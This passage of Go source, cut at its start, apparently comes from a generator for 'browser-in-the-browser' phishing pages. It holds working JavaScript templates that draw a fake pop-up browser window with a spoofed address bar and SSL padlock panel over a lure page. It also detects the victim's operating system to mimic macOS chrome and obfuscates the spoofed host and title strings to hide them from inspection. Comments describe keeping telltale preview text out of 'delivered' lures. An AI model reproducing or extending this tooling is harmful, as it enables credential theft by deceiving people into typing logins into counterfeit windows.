  s({{v_frame}},{width:w+'px',height:(h-HEAD)+'px',left:left+'px',top:(top+HEAD)+'px'});
}

function openWin(){
  paint();
  {{v_win}}.style.display='block';
  {{v_shell}}.style.display='block';
  {{v_frame}}.style.display='block';
  if(DIM){DIM.style.display='block';}
  {{v_pos}}();
{{frame_load}}
}

function closeWin(){
  {{v_win}}.style.display='none';
  {{v_shell}}.style.display='none';
  {{v_frame}}.style.display='none';
  {{v_frame}}.src='about:blank';
  if(DIM){DIM.style.display='none';}
  var p=document.getElementById('pop-ssl');if(p){p.classList.remove('visible');}
  var i=document.getElementById('pop-ssl-icon');if(i){i.classList.remove('visible');}
}

function toggleMax(){ big=!big; {{v_pos}}(); }

function toggleSSL(){
  var p=document.getElementById('pop-ssl'),i=document.getElementById('pop-ssl-icon');
  if(!p){return;}
  if(p.classList.contains('visible')){p.classList.remove('visible');if(i){i.classList.remove('visible');}}
  else{p.classList.add('visible');if(i){i.classList.add('visible');}}
}

// Drag by the title bar. The frame moves with the window at a fixed offset, which is
// why its position is recomputed rather than being a child transform.
function drag(){
  var bar=document.getElementById('pop-title-bar');
  if(!bar){return;}
  bar.addEventListener('mousedown',function(e){
    if(e.target.closest&&e.target.closest('.pop-control-btns')){return;}
    var r={{v_win}}.getBoundingClientRect();
    var dx=e.clientX-r.left,dy=e.clientY-r.top,w=r.width,h=r.height;
    var move=function(ev){ place(ev.clientX-dx,ev.clientY-dy,w,h); };
    var up=function(){document.removeEventListener('mousemove',move);document.removeEventListener('mouseup',up);};
    document.addEventListener('mousemove',move);document.addEventListener('mouseup',up);
    e.preventDefault();
  });
  bar.addEventListener('dblclick',toggleMax);
}

function init(){
  var on=function(id,fn){var e=document.getElementById(id);if(e){e.addEventListener('click',fn);}};
  on('pop-control-esc',closeWin);
  on('pop-control-min',closeWin);
  on('pop-control-max',toggleMax);
  on('pop-ssl-icon',toggleSSL);
  on('pop-ssl-head-esc',toggleSSL);
  on('bitb-trigger',openWin);
  // A lure page may offer several ways in; the block model marks each with
  // data-bitb-open so a page is not limited to one button.
  var ts=document.querySelectorAll('[data-bitb-open]');
  for(var i=0;i<ts.length;i++){ ts[i].addEventListener('click',openWin); }
  {{clone_bridge}}
  drag();
  window.addEventListener('resize',function(){
    if({{v_win}}.style.display==='block'){ {{v_pos}}(); }
  });
  {{auto_chrome}}
  {{banner_js}}
  {{designer_js}}
  if({{auto_open}}){openWin();}
}
window.bitbOpen=openWin;
if(document.readyState==='loading'){document.addEventListener('DOMContentLoaded',init);}else{init();}`

// bitbAutoChromeJS swaps the Windows chrome for the macOS one when the victim's
// platform says so. Upstream explicitly left this out ("Since I did not include
// automatic detection of the browser/OS combo used to visit our phishing page, you
// will have to use one of two or implement your own logic"), so it is an addition —
// and an honest one: the detection reads userAgentData.platform where available and
// falls back to the userAgent string, both of which a privacy browser can lie about.
// A wrong guess is a very visible tell, which is why a fixed chrome stays the default.
const bitbAutoChromeJS = `(function(){
  var p='';
  try{ p=(navigator.userAgentData&&navigator.userAgentData.platform)||''; }catch(e){}
  if(!p){ p=navigator.platform||navigator.userAgent||''; }
  if(!/mac|darwin|iphone|ipad/i.test(p)){return;}
  var d=document.documentElement;
  d.setAttribute('data-os','mac');
  var css=document.createElement('style');
  css.textContent={{mac_css}};
  document.head.appendChild(css);
  HEAD=58;
})();`

// bitbBannerJS is injected ONLY in preview mode. The text is long, unique to this
// generator and would be a giveaway in a delivered lure, so a live build contains
// none of it.
const bitbBannerJS = `(function(){
  var el=document.getElementById('pvbanner');
  if(!el){return;}
  el.setAttribute('style','position:fixed;left:0;right:0;bottom:0;z-index:99999;background:#2d2a1f;'+
    'border-top:1px solid #6b5f2a;color:#f0e2a0;padding:8px 12px;'+
    "font:600 12px -apple-system,Segoe UI,sans-serif");
  el.textContent='PREVIEW \u2014 the fake window is live, but it does NOT load '+
    (S.host||'the target')+'. Drag the title bar, open the padlock, maximize. '+
    'A real build loads the target in the frame.';
})();`

// bitbValues is the single source of the spoofed strings, so the markup form and the
// script form can never disagree about what the window claims to be.
func bitbValues(u *url.URL, title string, loc Locale) map[string]string {
	return map[string]string{
		"pre":   u.Scheme + ":",
		"host":  u.Host,
		"path":  uriPath(u),
		"title": title,
		"s1":    loc.SSLSecure,
		"s2":    loc.SSLCookies,
		"s3":    loc.SSLSettings,
	}
}

// bitbMarkup returns what goes into the HTML for each spoofed string.
//
// With obfuscation OFF the real text is in the markup, so the page reads correctly even
// with JavaScript disabled. With it ON the markup carries the obfuscated token instead
// (revb64, exactly as upstream injects it) or nothing at all (charcode, which has no
// textual form), and the loader paints the decoded values in.
//
// HONEST CONSEQUENCE, in the rest-gaps: an obfuscated build needs JavaScript. Without
// it the victim sees an OBFS…END token or an empty URL bar — which is worse than no
// obfuscation at all. Upstream has the same property.
func bitbMarkup(m BITBObf, vals map[string]string) map[string]string {
	out := map[string]string{}
	for k, v := range vals {
		switch BITBObf(normLower(string(m))) {
		case BITBObfRevB64:
			out[k] = revB64(v)
		case BITBObfCharCode:
			out[k] = ""
		default:
			out[k] = v
		}
	}
	return out
}

// bitbDesignerJS is the WYSIWYG bridge, injected in PREVIEW BUILDS ONLY.
//
// The preview iframe is sandboxed without allow-same-origin, so the designer cannot
// reach into its DOM — and widening that sandbox to get a nicer editor would trade a
// security property for convenience in a tool that renders attack pages in the
// operator's own browser. postMessage crosses the boundary without opening it, so the
// bridge reports upwards and takes instructions downwards:
//
//	up    {t:'geom',x,y,w,h}  after a drag or resize → the designer stores it, so what
//	                          the operator positioned on the canvas is what gets built
//	up    {t:'block',i}       a lure block was clicked → the designer selects it
//	up    {t:'ready'}         the preview finished wiring
//	down  {t:'sel',i}         highlight a block, so selecting in the form shows on canvas
//
// The server stays the single source of truth: the bridge never edits content, it only
// reports intent. That is why a dragged window cannot drift away from what is built.
//
// It also adds a resize grip, which the real artifact does not have — a browser window
// is resized by its OS frame, and a live build has no grip because there is no bridge.
const bitbDesignerJS = `(function(){
  function post(m){ try{ parent.postMessage(m,'*'); }catch(e){} }
  var w=document.getElementById('pop-window');
  // In a LIVE build the dimming sheet is what makes the window feel modal, so it must
  // swallow clicks on the page behind it. In the DESIGNER it would swallow the clicks
  // that select a lure block — the operator could only edit the part of the page the
  // window does not cover. Preview only, like everything else in this bridge.
  var dim=document.getElementById('bitb-dim');
  if(dim){ dim.style.pointerEvents='none'; }
  function geom(){
    var r=w.getBoundingClientRect();
    post({t:'geom',x:Math.round(r.left),y:Math.round(r.top),
          w:Math.round(r.width),h:Math.round(r.height)});
  }
  // Report after any drag or a maximize toggle. mouseup on the document catches the
  // drag that the window code itself handles, without duplicating its logic.
  document.addEventListener('mouseup',function(){ if(w&&w.style.display==='block'){ setTimeout(geom,0); } });

  // Click-to-select on the lure blocks. The outline styling lives in the page CSS
  // (RenderLure's designer branch), so this only has to manage the class.
  document.addEventListener('click',function(e){
    var el=e.target&&e.target.closest?e.target.closest('[data-lp]'):null;
    if(!el){return;}
    e.preventDefault(); e.stopPropagation();
    sel(parseInt(el.getAttribute('data-lp'),10));
    post({t:'block',i:parseInt(el.getAttribute('data-lp'),10)});
  },true);

  function sel(i){
    var all=document.querySelectorAll('[data-lp]');
    for(var k=0;k<all.length;k++){ all[k].classList.remove('lp-sel'); }
    var el=document.querySelector('[data-lp="'+i+'"]');
    if(el){ el.classList.add('lp-sel'); }
  }
  window.addEventListener('message',function(e){
    var m=e.data||{};
    if(m.t==='sel'){ sel(m.i); }
  });

  // Resize grip: a designer affordance, not part of the artifact.
  if(w){
    var g=document.createElement('div');
    g.setAttribute('style','position:absolute;right:0;bottom:0;width:16px;height:16px;'+
      'cursor:nwse-resize;z-index:100000;pointer-events:auto;'+
      'background:linear-gradient(135deg,transparent 50%,rgba(47,111,235,.85) 50%)');
    w.appendChild(g);
    g.addEventListener('mousedown',function(e){
      var r=w.getBoundingClientRect(), x0=e.clientX, y0=e.clientY;
      var mv=function(ev){
        place(Math.round(r.left),Math.round(r.top),
              Math.max(360,Math.round(r.width+ev.clientX-x0)),
              Math.max(240,Math.round(r.height+ev.clientY-y0)));
      };
      var up=function(){ document.removeEventListener('mousemove',mv);
        document.removeEventListener('mouseup',up); geom(); };
      document.addEventListener('mousemove',mv); document.addEventListener('mouseup',up);
      e.preventDefault(); e.stopPropagation();
    });
  }
  post({t:'ready'});
})();`

// ── string obfuscation ───────────────────────────────────────────────────────

// bitbStrings returns the decoder (empty for "none") and the JS object literal holding
// the spoofed strings. One shape for every method, so the page code does not branch.
func bitbStrings(m BITBObf, vals map[string]string) (decoder, obj string) {
	keys := []string{"pre", "host", "path", "title", "s1", "s2", "s3"}
	var b strings.Builder
	b.WriteString("var S={")
	for i, k := range keys {
		if i > 0 {
			b.WriteString(",")
		}
		b.WriteString(k)
		b.WriteString(":")
		switch BITBObf(normLower(string(m))) {
		case BITBObfRevB64:
			b.WriteString("D(" + jsString(revB64(vals[k])) + ")")
		case BITBObfCharCode:
			b.WriteString(charCodeJS(vals[k]))
		default:
			b.WriteString(jsString(vals[k]))
		}
	}
	b.WriteString("};")

	switch BITBObf(normLower(string(m))) {
	case BITBObfRevB64:
		// Upstream's scheme, ported: strip the OBFS/END wrapper, reverse, atob.
		return `function D(s){try{return atob(s.slice(4,-3).split('').reverse().join(''));}catch(e){return '';}}`, b.String()
	default:
		return "", b.String()
	}
}

// revB64 reproduces frameless-bitb's demo-obfuscator: base64, reversed, wrapped.
func revB64(s string) string {
	enc := b64Std(s)
	rev := []rune(enc)
	for i, j := 0, len(rev)-1; i < j; i, j = i+1, j-1 {
		rev[i], rev[j] = rev[j], rev[i]
	}
	return "OBFS" + string(rev) + "END"
}

// charCodeJS renders a string as String.fromCharCode(...) over its UTF-16 code units,
// so non-ASCII (every localised panel string) survives intact.
func charCodeJS(s string) string {
	if s == "" {
		return `""`
	}
	var b strings.Builder
	b.WriteString("String.fromCharCode(")
	for i, u := range utf16Units(s) {
		if i > 0 {
			b.WriteString(",")
		}
		fmt.Fprintf(&b, "%d", u)
	}
	b.WriteString(")")
	return b.String()
}

func normLower(s string) string { return strings.ToLower(strings.TrimSpace(s)) }
